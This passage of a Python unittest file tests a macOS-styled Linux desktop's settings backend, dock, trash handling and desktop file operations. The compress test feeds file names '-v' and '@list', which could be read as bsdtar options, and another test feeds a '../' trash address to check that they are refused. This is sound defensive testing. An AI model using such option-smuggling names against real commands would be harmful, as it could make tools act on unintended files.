        lines = [json.dumps({"kind": "action", "name": name, "args": {"uuid": "vpn"}}) + "\n" for name in ("network-up", "printer-x")]
        class Lines(list):
            def __iter__(self):
                yield from list.__iter__(self)
                end = time.monotonic() + 8
                while len(told) < 3 and time.monotonic() < end:
                    time.sleep(.01)
        with mock.patch.multiple(self.backend, run=run, emit=emit, read=lambda _: "quickintosh", network_info=lambda: {"profiles": [{"uuid": "vpn"}]}), \
                mock.patch.dict(sys.modules, cloud=mock.Mock(_MANAGER=None)), mock.patch.object(sys, "stdin", Lines(lines)):
            self.backend.worker()
        self.assertEqual([t[1] for t in told], [None, "printer-x", "network-up"])
        self.assertEqual(told[2][2], "The network did not respond. Check the connection and try again.")

    def test_one_bad_option_does_not_stop_the_others(self):
        now = {"general:border_size": 1, "decoration:shadow:render_power": 3, "decoration:rounding": 10}
        applied = []
        self.cursor.apply.side_effect = ValueError("no such cursor")
        with mock.patch.multiple(self.backend, activate_files=mock.Mock(), restore_files=mock.Mock(), input_values=lambda keys: {k: now.get(k) for k in keys if k in now},
                                 apply_options=lambda values: applied.append(dict(values))), \
                mock.patch.multiple(self.backend.compositor_policy, apply_native_workspace=mock.Mock(), apply_native_windows=mock.Mock()):
            wanted = {"general:border_size": 2, "decoration:shadow:render_power": 4.6, "decoration:rounding": 900, "nothing:known": 1, "decoration:dim_strength": .5}
            with self.assertRaises(ValueError) as caught:
                self.backend.runtime(wanted)
            for part in ("no such cursor", "Unsupported input setting.", "decoration:dim_strength"):
                self.assertIn(part, str(caught.exception))
            self.assertEqual({k: v for step in applied for k, v in step.items()}, {"general:border_size": 2, "decoration:shadow:render_power": 4})

    def test_a_letter_alone_is_no_shortcut(self):
        bind = {"description": "Files", "modmask": 64, "key": "E", "dispatcher": "exec", "arg": "x"}
        for value, refused in (("A", True), ("Shift+A", True), ("Return", True), ("code:47", True), ("F5", False), ("Print", False), ("XF86AudioMute", False), ("Super+A", False)):
            with mock.patch.multiple(self.backend, editable_shortcut=lambda *_: True, create=True):
                try:
                    with mock.patch.object(self.backend, "run", lambda *a, **k: json.dumps([bind])), mock.patch.object(self.backend, "shortcut_defaults", lambda *a: {"Files": {}}, create=True):
                        self.backend.save_shortcut({"label": "Files", "value": value})
                    error = ""
                except Exception as problem:  # what comes after the check is not wanted here
                    error = str(problem)
            self.assertEqual("modifier key" in error, refused, (value, error))

    def test_files_are_found_whatever_the_case(self):
        others = {name: mock.Mock(**{kind: type(kind, (), {})}) for name, kind in (("app_ops", "AppOperations"), ("cleanup_ops", "CleanupOperations"))}
        with mock.patch.dict(sys.modules, others), mock.patch.dict(os.environ, {"TZ": "America/Los_Angeles"}):
            time.tzset()
            storage = load(REPO / "overlay/settingsapp/storage.py", "settings_storage")
            storage.CACHE = self.home / "cache"
            db = storage.database(self.home)
            self.addCleanup(db.close)
            # Half past six in the evening of the first of June there, the second in Greenwich.
            db.execute("INSERT INTO files VALUES (?,?,?,?,?,?,?)", ("/home/x/CAMI\u00d3N.txt", "Documents", 10, 1780363800 * 10 ** 9, "1", 1, 1))
            for term in ("cami\u00f3n", "CAMI\u00d3N", "2026-06-01"):
                self.assertEqual([row["date"] for row in storage.files(db, {"search": term})], ["2026-06-01"], term)
        time.tzset()

    def test_the_home_folder_of_a_flatpak_off_and_on_again(self):
        """Off writes !home and !host. On again an app that asks for all files has them again, not the home folder alone."""
        override = self.home / ".local/share/flatpak/overrides/org.app"
        override.parent.mkdir(parents=True)
        asked, told = {}, []
        def run(args, timeout=8, check=True):
            if args[1] == "info":
                return asked["manifest"]
            if "--show" in args:
                return override.read_text() if override.exists() else ""
            told.append(args[3:-1])
            tokens = [("!" if flag.startswith("--no") else "") + flag.split("=")[1] for flag in args[3:-1]]
            old = re.findall(r"filesystems=(.*)", override.read_text())[0].split(";")[:-1] if override.exists() and "filesystems=" in override.read_text() else []
            names = {token.lstrip("!") for token in tokens}
            override.write_text("[Context]\nfilesystems=" + "".join(t + ";" for t in [o for o in old if o.lstrip("!") not in names] + tokens) + "\n")
            return ""
        def turn(on):
            self.backend.action("flatpak-permission", {"app": "org.app", "permission": "home", "enabled": on})
            return self.backend.permissions("org.app")["grants"]["home"]
        with mock.patch.multiple(self.backend, run=run, HOME=self.home, read=lambda _: "quickintosh", privacy_info=lambda: {"flatpaks": [{"id": "org.app"}]}):
            for manifest, extra, left in (("host;", "", []), ("home;xdg-music;", "", []), ("host;", "!xdg-music;", ["!xdg-music"]), ("xdg-music;", "", ["home"])):
                asked["manifest"] = f"[Context]\nfilesystems={manifest}\n"
                override.write_text(f"[Context]\nsockets=!x11;\nfilesystems={extra}\n" if extra else "[Context]\nsockets=!x11;\n")
                self.assertFalse(turn(False))
                self.assertTrue(turn(True), manifest)
                self.assertEqual([t for line in re.findall("filesystems=(.*)", override.read_text()) for t in line.split(";") if t], left, manifest)

    def test_the_rest_of_a_flatpak_override_stays_as_it_was(self):
        real, link = self.home / "dotfiles/org.app", self.home / "org.app"
        real.parent.mkdir()
        link.symlink_to(real)
        text = "# mine\n[Context]\n# files\nfilesystems=!home;xdg-music:ro;!host;\nSockets=!x11;\n\n[Environment]\nfilesystems=!home;\nA=100%;b=c\n"
        real.write_text(text)
        real.chmod(0o640)
        self.assertTrue(self.backend.allow_home_again(link))
        self.assertEqual(real.read_text(), text.replace("!home;xdg-music:ro;!host;", "xdg-music:ro;", 1))
        self.assertTrue(link.is_symlink())
        self.assertEqual((stat.S_IMODE(real.stat().st_mode), [p.name for p in real.parent.iterdir()]), (0o640, ["org.app"]))
        self.assertFalse(self.backend.allow_home_again(link))
        self.assertFalse(self.backend.allow_home_again(self.home / "nothing"))
        loop = self.home / "loop"
        loop.symlink_to(loop)
        self.assertFalse(self.backend.allow_home_again(loop))
        real.write_text(text)
        with mock.patch.object(self.backend.shutil, "copymode", side_effect=OSError), self.assertRaises(OSError):
            self.backend.allow_home_again(link)
        self.assertEqual((real.read_text(), [p.name for p in real.parent.iterdir()]), (text, ["org.app"]))

    def test_audio_ports_of_every_kind(self):
        found = {"sinks": [{"name": "s", "ports": [{"name": "speaker", "description": "Speakers"}]}], "sources": [{"name": "m", "ports": []}],
                 "cards": [{"name": "c", "ports": {"p": {"type": "x"}}}]}
        with mock.patch.object(self.backend, "run", lambda command, **_: json.dumps(found[command[-1]])):
            self.assertEqual(self.backend.audio_devices("sinks")[0]["ports"], {"speaker": {"name": "speaker", "description": "Speakers"}})
            self.assertEqual((self.backend.audio_devices("sources")[0]["ports"], self.backend.audio_devices("cards")[0]["ports"]), ({}, {"p": {"type": "x"}}))

    def test_a_login_item_that_is_no_text(self):
        folder = self.home / ".config/autostart"
        folder.mkdir(parents=True)
        (folder / "bad.desktop").write_bytes(b"[Desktop Entry]\nName=caf\xe9\n")
        (folder / "good.desktop").write_text("[Desktop Entry]\nName=Good\n")
        parts = self.home / "xdg/autostart"
        parts.mkdir(parents=True)
        hidden = lambda name: f"[Desktop Entry]\nName={name}\nNoDisplay=true\n"
        (parts / "part.desktop").write_text(hidden("Bus"))
        (folder / "ours.desktop").write_text(hidden("Ours"))
        for place in (parts, folder):
            (place / "again.desktop").write_text(hidden("Again"))
        (folder / "off.desktop").write_text("[Desktop Entry]\nName=Off\nNoDisplay=true\nHidden=true\n")
        with mock.patch.object(self.backend, "SYSTEM_AUTOSTART", parts):
            names = {item["name"] for item in self.backend.login_items()["items"]}
        self.assertEqual(names & {"Good", "Off", "Again", "Bus", "Ours"}, {"Good", "Off", "Again"})

    def test_shortcuts_without_keys_come_last(self):
        binds = [{"description": "Mac: Save", "modmask": 64, "key": "S"}, {"description": "Spotlight", "modmask": 64, "key": "space"}]
        defaults = {"Rice file manager": "Super+E", "Toggle fullscreen": "Super+F", "Spotlight": "Super+space"}
        with mock.patch.object(self.backend, "run", lambda *a, **k: json.dumps(binds)), mock.patch.object(self.backend, "shortcut_defaults", lambda: defaults), \
                mock.patch.object(self.backend, "shortcut_overrides", lambda: {}), mock.patch.object(self.backend, "keyboard_profile", lambda: "macos"):
            items = self.backend.shortcuts_info()["items"]
        caps = js("ShortcutGroups.js", "['Super', 'bracketleft', 'F5', 'W'].map(keyCap)", folder=REPO / "overlay/settingsapp")
        self.assertEqual(caps, ["⌘", "[", "F5", "W"])
        groups = js("ShortcutGroups.js", f"buildIndex({json.dumps(items)}, true, text => text).map(group => [group.title, group.items.map(item => [item.caption, item.key, item.editable])])", folder=REPO / "overlay/settingsapp")
        self.assertEqual(groups, [["Everyday shortcuts", [["Spotlight", "Super+space", True]]], ["Mac shortcuts", [["Save", "Super+S", False]]],
                                  ["Without a shortcut", [["Toggle fullscreen", "", True], ["Open Finder", "", True]]]])


class DockState(unittest.TestCase):
    def test_saves_that_overlap_end(self):
        """Quickshell starts a program that is told to run while it runs once more by itself."""
        text = (REPO / "overlay/ui/dock/Dock.qml").read_text(encoding="utf-8")
        save = re.search(r"^    function saveState\(\) {.*?^    }", text, re.S | re.M)[0]
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "d.js").write_text("""
let starts = 0, queue = [];
const dockRoot = {pinnedApps: [1], pinnedFiles: [], hiddenDestinations: [], _stateDir: "d", _statePath: "d/s"};
const _stateSave = {_on: false, _next: false, again: false, command: [], get running() { return this._on; },
    set running(v) { if (this._on) { this._next = v; return; } this._on = v; if (v) { starts++; this.used = this.command[2]; } },
    exit() { this._on = false; if (this.again) { this.again = false; queue.push(saveState); } if (this._next) { this._next = false; this.running = true; } queue.splice(0).forEach(f => f()); }};
%s
saveState(); dockRoot.pinnedApps = [1, 2]; saveState(); dockRoot.pinnedApps = [1, 2, 3]; saveState();
for (let i = 0; i < 50 && _stateSave.running; i++) _stateSave.exit();
""" % save, encoding="utf-8")
            starts, last = js("d.js", "[starts, _stateSave.used]", folder=Path(folder))
        self.assertEqual(starts, 2)
        self.assertIn("[1,2,3]", last)


class RecentFiles(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        for patch in (mock.patch.dict(os.environ, {"HOME": folder.name}), mock.patch.dict(sys.modules, {name: mock.MagicMock() for name in ("PIL", "window_identity", "window_navigation", "window_query")})):
            patch.start()
            self.addCleanup(patch.stop)
        with mock.patch.object(sys, "path", [str(REPO / "overlay/tahoedock")] + sys.path):
            self.dock = load(REPO / "overlay/tahoedock/backend.py", "dock_backend")
        self.dock.STATE = Path(folder.name)
        self.dock._recent_file = Path(folder.name) / "recent-files.json"

    def test_files_with_something_else_in_them(self):
        for text in ("[]", "null", "3", '{"/a": "x"}', "{"):
            self.dock._recent_file.write_text(text)
            (self.dock.STATE / "recent-removed.json").write_text(text)
            self.assertEqual(self.dock.journal(), {}, text)
            self.assertIsInstance(self.dock.recent_policy().get("paths", {}), dict, text)
        (self.dock.STATE / "recent-removed.json").write_text('{"clearBefore": null, "paths": {"/a": "x", "/b": 3}}')
        self.assertEqual(self.dock.recent_policy(), {"clearBefore": 0, "paths": {"/a": 0, "/b": 3}})
        self.dock._recent_file.write_text('{"/a": 5}')
        self.assertEqual(self.dock.journal(), {"/a": 5})

    def test_a_link_to_nothing_in_the_trash(self):
        (self.dock.STATE / "files").mkdir()
        (self.dock.STATE / "files/link").symlink_to("nowhere")
        with mock.patch.object(self.dock, "trash_root", lambda: self.dock.STATE):
            self.assertEqual((self.dock.trashcount(), [item["name"] for item in self.dock.trashfiles()]), (1, ["link"]))

    MOUNTS = "\n".join((
        r"22 1 259:2 / / rw shared:1 - ext4 /dev/nvme0n1p2 rw",
        r"30 22 259:1 / /boot/efi rw - vfat /dev/nvme0n1p1 rw",
        r"31 22 0:40 / /mnt/nas rw - nfs4 nas:/share rw",
        r"32 22 0:41 / /run/user/1000/gvfs rw - fuse.gvfsd-fuse gvfsd-fuse rw",
        r"33 22 8:1 / /run/media/me/Fotos\040für\134Oma rw shared:9 master:2 - fuseblk /dev/sda1 rw",
        r"34 22 8:2 / /run/media/me/Quiet rw - ext4 /dev/sda2 rw",
        r"35 22 0:42 /@data /data rw - btrfs /dev/sdb1 rw",
        r"36 22 0:42 /@wanted /srv rw - btrfs /dev/sdb1 rw",
        "37 22 8:3 / /run/media/me/\u5199\u771f\u30002024\u00a0x rw - exfat /dev/sdc1 rw",
        "", "broken"))

    def test_the_drives_that_can_have_a_trash(self):
        fstab = "# x\nUUID=1 /run/media/me/Quiet ext4 defaults,x-gvfs-notrash 0 0\nUUID=2\t/srv  btrfs  subvol=@wanted,x-gvfs-trash 0 0"
        self.assertEqual(self.dock.trash_places.drives(self.MOUNTS, fstab), ["/run/media/me/Fotos für\\Oma", "/srv", "/run/media/me/\u5199\u771f\u30002024\u00a0x"])

    def drive(self, name, kind=".Trash-7", files=("a",)):
        top = self.dock.STATE / name
        for part in ("files", "info"):
            (top / kind / part).mkdir(parents=True)
        for file in files:
            (top / kind / "files" / file).write_text("x")
        return top

    def test_trash_folders_of_drives(self):
        places = self.dock.trash_places
        own, shared, loose = self.drive("own"), self.drive("shared", ".Trash/7"), self.drive("loose", ".Trash/7")
        (shared / ".Trash").chmod(0o1777)
        (self.dock.STATE / "link").mkdir()
        (self.dock.STATE / "link/.Trash-7").symlink_to(own / ".Trash-7")
        (self.dock.STATE / "again").symlink_to(own)  # the same drive in a second place
        tops = [own, self.dock.STATE / "again", shared, loose, self.dock.STATE / "link", self.dock.STATE / "gone"]
        found = [(own, own / ".Trash-7"), (shared, shared / ".Trash/7")]
        self.assertEqual(places.folders(tops, 7), found)
        real = Path.lstat
        def lstat(path):
            if own in path.parents:
                raise OSError(5, "Input/output error")
            return real(path)
        with mock.patch.object(Path, "lstat", lstat):
            self.assertEqual(places.folders([own, shared], 7), found[1:])

    def test_the_trash_of_another_drive(self):
        name = "Grüße 100% `a\\b.txt"
        top = self.drive("USB é", files=(name, "damaged", "\\odd"))
        info = top / ".Trash-7/info"
        (info / (name + ".trashinfo")).write_text("[Trash Info]\nPath=" + urllib.parse.quote("Bilder/" + name) + "\nDeletionDate=2026-12-01T10:00:00\n", encoding="utf-8")
        (info / "damaged.trashinfo").write_bytes(b"\xff\xfe nonsense")
        home = self.drive("home", "Trash", files=("\\start", "plain")) / "Trash"
        drives = self.dock._drives
        with mock.patch.object(self.dock, "trash_root", lambda: home), mock.patch.object(drives, "places", [(top, top / ".Trash-7")]), mock.patch.object(drives, "total", 3):
            self.assertEqual(self.dock.trashcount(), 5)
            items = {item["name"]: item for item in self.dock.trashfiles()}
            self.assertEqual(len(items), 5, "as many as are counted")
            self.assertEqual(items[name]["original"], str(top / "Bilder" / name))
            self.assertEqual(self.dock.trashed_from(items[name]["trashUri"]), str(top / "Bilder" / name))
            self.assertRaises(ValueError, self.dock.trashed_from, "trash:///../x")
            shutil.rmtree(top)  # pulled out, before that is noticed
            self.assertEqual(len(self.dock.trashfiles()), 2)

    def test_addresses_of_trashed_items(self):
        address = self.dock.trash_places.address
        self.assertEqual(address(Path("/h/Trash/files/a b"), True), "trash:///a%20b")
        self.assertEqual(address(Path("/h/Trash/files/\\a"), True), "trash:///%60%5Ca")
        # GVfs: the file:// address with \ for /, quoted once more.
        self.assertEqual(address(Path("/m/ü x/.Trash-7/files/a;b"), False), "trash:///%5Cm%5C%25C3%25BC%2520x%5C.Trash-7%5Cfiles%5Ca%253Bb")

    def test_a_drive_that_comes_and_goes(self):
        places, told, watched = self.dock.trash_places, [], []
        top = self.drive("usb", ".Trash-%d" % os.getuid(), files=("a", "b"))
        drives = places.Drives(lambda: told.append(drives.total), lambda tops, trash: watched.append((tops, trash)))
        there = [str(top)]
        with mock.patch.object(places, "drives", lambda *_: there):
            drives.look(); drives.look()
            there = []
            drives.look()
        self.assertEqual((told, watched[0], watched[-1]), ([2, 0], ([str(top)], [top / (".Trash-%d" % os.getuid())]), ([], [])))


class DesktopFiles(unittest.TestCase):
    """overlay/desktop-files/operations.py: what is ours in it."""

    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.desk = Path(folder.name) / "Desktop"
        self.desk.mkdir()
        self.backend = load(REPO / "overlay/quicklook/backend.py", "quicklook_backend")
        with mock.patch.dict(sys.modules, backend=self.backend), mock.patch.object(sys, "path", list(sys.path)):
            self.module = load(REPO / "overlay/desktop-files/operations.py", "desktop_operations")
        self.ops = self.module.Operations(Path(folder.name) / "data")

    def file(self, name, text="x"):
        (self.desk / name).write_text(text, encoding="utf-8")
        return str(self.desk / name)

    def compress(self, *paths):
        made, = self.ops.perform({"operation": "compress", "paths": list(paths)})
        with zipfile.ZipFile(made) as archive:
            return Path(made).name, sorted(archive.namelist())

    def test_trash_of_a_folder_that_may_not_be_moved(self):
        tree = self.desk / "Tree"
        tree.mkdir()
        self.file("Tree/inside")
        with mock.patch.object(self.backend.os, "rename", side_effect=PermissionError(13, "Permission denied")), self.assertRaises(OSError):
            self.ops.trash_file(str(tree))
        self.assertEqual([p.name for p in tree.iterdir()], ["inside"])
        self.assertEqual([p for p in self.ops.trash.rglob("*") if p.is_file()], [])

    @unittest.skipIf(os.geteuid() == 0, "root may change everything")
    def test_trash_of_another_drive_leaves_no_copies(self):
        def other_drive(_a, _b):
            raise OSError(self.backend.errno.EXDEV, "Invalid cross-device link")
        tree = self.desk / "Tree"
        (tree / "closed").mkdir(parents=True)
        self.file("Tree/closed/inside")
        self.file("Tree/secret")
        (tree / "secret").chmod(0)
        (tree / "closed").chmod(0o500)
        self.addCleanup((tree / "closed").chmod, 0o700)
        with mock.patch.object(self.backend.os, "rename", other_drive):
            self.assertRaises(OSError, self.ops.trash_file, str(tree))
            self.assertRaises(OSError, self.ops.trash_file, str(tree / "closed/inside"))
        self.assertTrue((tree / "closed/inside").exists())
        self.assertEqual([p for p in self.ops.trash.rglob("*") if p.is_file()], [])

    def test_a_name_that_is_not_utf8(self):
        odd = os.fsdecode(b"/tmp/a\xf1o")
        self.assertEqual(self.backend.local_path("file:///tmp/a%F1o"), Path(odd))
        with mock.patch.object(self.module, "move_path"), mock.patch.object(self.module.Path, "exists", return_value=True, create=True):
            step = self.ops.trash_file(odd)
        self.assertIn("Path=/tmp/a%F1o\n", Path(step["meta"]).read_text())

    @unittest.skipUnless(shutil.which("bsdtar"), "no bsdtar")
    def test_compress(self):
        note, odd = self.file("a\u00f1o.txt"), self.file("@list")
        self.file("a\u00f1o.txt.zip", "mine")
        self.assertEqual(self.compress(note), ("a\u00f1o.txt 2.zip", ["a\u00f1o.txt"]))
        self.assertEqual((self.desk / "a\u00f1o.txt.zip").read_text(), "mine")
        name, inside = self.compress(note, odd, self.file("-v"))
        self.assertEqual((name, [Path(n).name for n in inside]), ("Archive.zip", ["-v", "@list", "a\u00f1o.txt"]))
        self.assertEqual(self.ops.undo_stack[-1], [{"kind": "trash", "path": str(self.desk / "Archive.zip")}])
        self.assertEqual([p.name for p in self.desk.glob(".*")], [])

    @unittest.skipUnless(shutil.which("bsdtar"), "no bsdtar")
    def test_compress_fails(self):
        if os.geteuid() == 0:
            self.skipTest("root reads everything")
        secret = self.file("secret")
        os.chmod(secret, 0)
        with self.assertRaises(RuntimeError):
            self.compress(secret)
        self.assertEqual([p.name for p in self.desk.iterdir()], ["secret"])
        self.assertEqual(self.ops.undo_stack, [])

    def names(self, folder=None):
        return sorted(p.name for p in (folder or self.desk).iterdir())

    def test_a_drop_on_a_folder_can_be_undone(self):
        (self.desk / "Folder").mkdir()
        note = self.file("note.txt")
        made = self.ops.perform({"operation": "transfer", "paths": [Path(note).as_uri()], "destination": str(self.desk / "Folder"), "mode": "move"})
        self.assertEqual((made, self.names()), ([str(self.desk / "Folder/note.txt")], ["Folder"]))
        self.assertEqual(self.ops.perform({"operation": "undo"}), [note])
        self.assertEqual(self.names(), ["Folder", "note.txt"])
        self.ops.perform({"operation": "redo"})
        self.assertEqual(self.names(self.desk / "Folder"), ["note.txt"])

    def test_the_desktop_selects_only_what_is_on_it(self):
        here, inside = str(self.desk / "a"), str(self.desk / "Folder/b")
        for operation in ("undo", "redo"):
            self.assertEqual(self.module.shown({"operation": operation, "destination": str(self.desk)}, [here, inside]), [here])
        self.assertEqual(self.module.shown({"operation": "transfer", "destination": str(self.desk / "Folder")}, [inside]), [])
        self.assertEqual(self.module.shown({"operation": "transfer", "destination": str(self.desk), "token": 3}, [here]), [here])

    def test_a_step_that_cannot_be_undone_does_not_block_the_others(self):
        for name in ("one", "two", "three"):
            self.ops.perform({"operation": "rename", "paths": [self.file(name)], "name": name.upper() + "!"})
        (self.desk / "THREE!").unlink()
        self.file("two", "another")
        with self.assertRaises(FileNotFoundError):
            self.ops.perform({"operation": "undo"})
        with self.assertRaises(FileExistsError):
            self.ops.perform({"operation": "undo"})
        self.assertEqual((self.desk / "two").read_text(), "another")
        self.assertEqual(self.ops.perform({"operation": "undo"}), [str(self.desk / "one")])
        self.assertEqual(self.ops.perform({"operation": "undo"}), [])

    def test_the_rest_of_a_group_is_undone(self):
        files = [self.file(n) for n in ("a", "b", "c")]
        (self.desk / "Folder").mkdir()
        self.ops.perform({"operation": "transfer", "paths": files, "destination": str(self.desk / "Folder"), "mode": "move"})
        (self.desk / "Folder/b").unlink()
        with self.assertRaises(FileNotFoundError):
            self.ops.perform({"operation": "undo"})
        self.assertEqual(self.names(), ["Folder", "a", "c"])
        self.assertEqual(self.ops.undo_stack, [])

    def test_a_full_disk_leaves_no_half_file(self):
        (self.desk / "Folder").mkdir()
        (self.desk / "Tree").mkdir()
        self.file("Tree/inside")
        big = self.file("big")

        def full(_in, out, *_):
            out.write(b"half")
            raise OSError(28, "No space left on device")
        with mock.patch.object(self.backend, "copy_bytes", full), self.assertRaises(OSError):
            self.backend.transfer([big], str(self.desk / "Folder"))
        with mock.patch.object(self.backend.shutil, "copy2", side_effect=OSError(28, "full")), \
                mock.patch.object(self.backend.shutil, "copytree", side_effect=OSError(28, "full")), self.assertRaises(OSError):
            self.backend.transfer([str(self.desk / "Tree")], str(self.desk / "Folder"))
        self.assertEqual((self.names(self.desk / "Folder"), self.names()), ([], ["Folder", "Tree", "big"]))
        self.backend.transfer([str(self.desk / "Tree"), big], str(self.desk / "Folder"))
        self.assertEqual(self.names(self.desk / "Folder/Tree"), ["inside"])

    def test_a_full_disk_noticed_at_the_end(self):
        """A small file is written when it is closed."""
        (self.desk / "Folder").mkdir()
        note = self.file("note", "x" * 5000)
        script = ("import resource, signal, sys; sys.path.insert(0, sys.argv[1]); import backend; signal.signal(signal.SIGXFSZ, signal.SIG_IGN);"
                  "resource.setrlimit(resource.RLIMIT_FSIZE, (1000, 1000)); backend.transfer([sys.argv[2]], sys.argv[3])")
        done = subprocess.run([sys.executable, "-B", "-c", script, str(REPO / "overlay/quicklook"), note, str(self.desk / "Folder")], capture_output=True, text=True)
        self.assertIn("File too large", done.stderr)
        self.assertEqual(self.names(self.desk / "Folder"), [])

    def test_a_folder_with_something_that_cannot_be_copied(self):
        (self.desk / "Folder").mkdir()
        (self.desk / "Tree").mkdir()
        self.file("Tree/inside")
        os.mkfifo(self.desk / "Tree/pipe")
        with self.assertRaises(shutil.Error):
            self.backend.transfer([str(self.desk / "Tree")], str(self.desk / "Folder"))
        self.assertEqual(self.names(self.desk / "Folder/Tree"), ["inside"])
        with self.assertRaises(shutil.Error):  # nor may a move leave two
            self.backend.copy_path(self.desk / "Tree", self.desk / "Copy", whole=True)
        self.assertEqual(self.names(), ["Folder", "Tree"])

    def test_between_drives(self):
        def other_drive(_a, _b):
            raise OSError(self.backend.errno.EXDEV, "Invalid cross-device link")
        (self.desk / "Drive").mkdir()
        (self.desk / "Tree").mkdir()
        self.file("Tree/inside")
        note = self.file("note")
        with mock.patch.object(self.backend.os, "rename", other_drive):
            self.ops.perform({"operation": "transfer", "paths": [note, str(self.desk / "Tree")], "destination": str(self.desk / "Drive"), "mode": "move"})
            self.assertEqual((self.names(), self.names(self.desk / "Drive")), (["Drive"], ["Tree", "note"]))
            with mock.patch.object(self.backend, "copy_bytes", side_effect=OSError(28, "full")), self.assertRaises(OSError):
                self.backend.move_path(self.desk / "Drive/note", self.desk / "note")
            self.assertEqual((self.names(), self.names(self.desk / "Drive")), (["Drive"], ["Tree", "note"]))
            self.ops.perform({"operation": "undo"})
        self.assertEqual((self.names(), self.names(self.desk / "Tree")), (["Drive", "Tree", "note"], ["inside"]))

    @contextlib.contextmanager
    def other_drive(self):
        with mock.patch.object(self.backend.os, "rename", side_effect=OSError(self.backend.errno.EXDEV, "Invalid cross-device link")):
            yield

    @unittest.skipIf(os.geteuid() == 0, "root may change everything")
    def test_a_read_only_folder_moves_to_another_drive(self):
        (self.desk / "Drive").mkdir()
        (self.desk / "Tree/closed").mkdir(parents=True)
        self.file("Tree/closed/inside")
        self.file("Tree/z")
        (self.desk / "Tree/closed").chmod(0o500)
        self.addCleanup(lambda: (self.desk / "Drive/Tree/closed").chmod(0o700))
        with self.other_drive():
            self.ops.perform({"operation": "transfer", "paths": [str(self.desk / "Tree")], "destination": str(self.desk / "Drive"), "mode": "move"})
        self.assertEqual((self.names(), self.names(self.desk / "Drive/Tree/closed")), (["Drive"], ["inside"]))
        self.assertEqual((self.desk / "Drive/Tree/closed").stat().st_mode & 0o777, 0o500)

    def test_an_original_that_cannot_be_removed(self):
        (self.desk / "Drive").mkdir()
        (self.desk / "Tree").mkdir()
        with self.other_drive(), mock.patch.object(self.backend.shutil, "rmtree", side_effect=PermissionError(13, "Permission denied")), self.assertRaises(self.backend.Partly) as caught:
            self.ops.perform({"operation": "transfer", "paths": [str(self.desk / "Tree")], "destination": str(self.desk / "Drive"), "mode": "move"})
        self.assertEqual((caught.exception.paths, caught.exception.left), ([str(self.desk / "Drive/Tree")], []))
        self.assertIn("original could not be removed", str(caught.exception))
        self.assertEqual(self.ops.undo_stack, [], "the copy may be the only complete one")
        notes, unlink = [self.file("n1"), self.file("n2")], Path.unlink
        def stuck(path, **options):
            if str(path) in notes:
                raise PermissionError(13, "Permission denied")
            unlink(path, **options)
        with self.other_drive(), mock.patch.object(Path, "unlink", stuck), self.assertRaises(self.backend.Partly) as caught:
            self.ops.perform({"operation": "transfer", "paths": notes, "destination": str(self.desk / "Drive"), "mode": "move"})
        self.assertTrue(str(caught.exception).startswith("2 of 2 items: "), caught.exception)
        self.ops.perform({"operation": "undo"})  # the copies go, not the originals
        self.assertEqual((self.names(), self.names(self.desk / "Drive")), (["Drive", "Tree", "n1", "n2"], ["Tree"]))

    def test_a_name_taken_while_copying(self):
        (self.desk / "Folder").mkdir()
        (self.desk / "Tree").mkdir()
        self.file("Tree/inside")
        source, real = self.file("a.iso", "mine"), self.backend.copy_bytes
        def slow(inp, out):
            real(inp, out)
            for name in ("a.iso", "Tree"):
                (self.desk / "Folder" / name).touch()
        with mock.patch.object(self.backend, "copy_bytes", slow):
            made = self.backend.transfer([source, str(self.desk / "Tree")], str(self.desk / "Folder"))
        self.assertEqual([Path(p).name for p in made], ["a 2.iso", "Tree 2"])
        self.assertEqual(((self.desk / "Folder/a.iso").read_text(), Path(made[0]).read_text()), ("", "mine"))

    def test_links_copied_elsewhere_still_lead_somewhere(self):
        (self.desk / "Folder").mkdir()
        (self.desk / "Tree").mkdir()
        note = self.file("Tree/note", "text")
        for name, to in (("near", "Tree/note"), ("dir", "Tree"), ("far", note), ("up", ".")):
            (self.desk / name).symlink_to(to)
        self.backend.transfer([str(self.desk / n) for n in ("near", "dir", "far")], str(self.desk / "Folder"))
        folder = self.desk / "Folder"
        self.assertEqual([(folder / n).read_text() for n in ("near", "dir/note", "far")], ["text"] * 3)
        self.assertEqual([(folder / n).is_symlink() for n in ("near", "dir", "far")], [False, False, True])
        with self.assertRaises(ValueError):
            self.backend.transfer([str(self.desk / "up")], str(folder))
        with mock.patch.object(self.backend.os, "symlink", side_effect=PermissionError(1, "FAT")):
            self.backend.transfer([str(self.desk / "far")], str(folder))
        self.assertEqual(((folder / "far 2").read_text(), (folder / "far 2").is_symlink()), ("text", False))

    def paste(self, clipboard, then=None):
        """Paste with this clipboard, which is `then` afterwards: what was written to it."""
        real, written, reads = subprocess.run, [], []
        def run(command, **options):
            if command[0] == "wl-paste":
                reads.append(1)
                return subprocess.CompletedProcess(command, 0, (then if then is not None and len(reads) > 1 else clipboard).encode())
            if command[0] == "wl-copy":
                written.append(options.get("input", "cleared"))
                return subprocess.CompletedProcess(command, 0)
            return real(command, **options)
        with mock.patch.object(subprocess, "run", run):
            try:
                self.ops.perform({"operation": "paste", "destination": str(self.desk / "Folder")})
            except self.backend.Partly as error:
                return written, str(error)
        return written, ""

    def test_one_file_that_fails_does_not_stop_the_others(self):
        (self.desk / "Folder").mkdir()
        urls = [Path(self.file(name)).as_uri() for name in "abc"]
        cut = "\n".join(["cut", *urls])
        (self.desk / "b").unlink()
        written, message = self.paste(cut)
        self.assertEqual((self.names(self.desk / "Folder"), written), (["a", "c"], ["cut\n" + urls[1]]), "only b is still cut")
        self.assertTrue(message.startswith("1 of 3 items: "), message)
        self.file("b")
        self.assertEqual(self.paste("cut\n" + urls[1]), (["cleared"], ""))
        self.assertEqual(self.names(self.desk / "Folder"), ["a", "b", "c"])
        self.ops.perform({"operation": "undo"})
        self.ops.perform({"operation": "undo"})
        self.assertEqual(self.names(), ["Folder", "a", "b", "c"])
        (self.desk / "b").unlink()
        self.assertEqual(self.paste(cut, then="copy\nfile:///else")[0], [], "something else was copied meanwhile")

    def test_a_full_disk_stops_the_rest(self):
        (self.desk / "Folder").mkdir()
        files, tried = [self.file(name) for name in "abc"], []
        def full(_in, _out):
            tried.append(1)
            raise OSError(28, os.strerror(28))
        with mock.patch.object(self.backend, "copy_bytes", full):
            for do in (lambda: self.ops.perform({"operation": "transfer", "paths": files, "destination": str(self.desk / "Folder")}), lambda: self.backend.transfer(files, str(self.desk / "Folder"))):
                tried.clear()
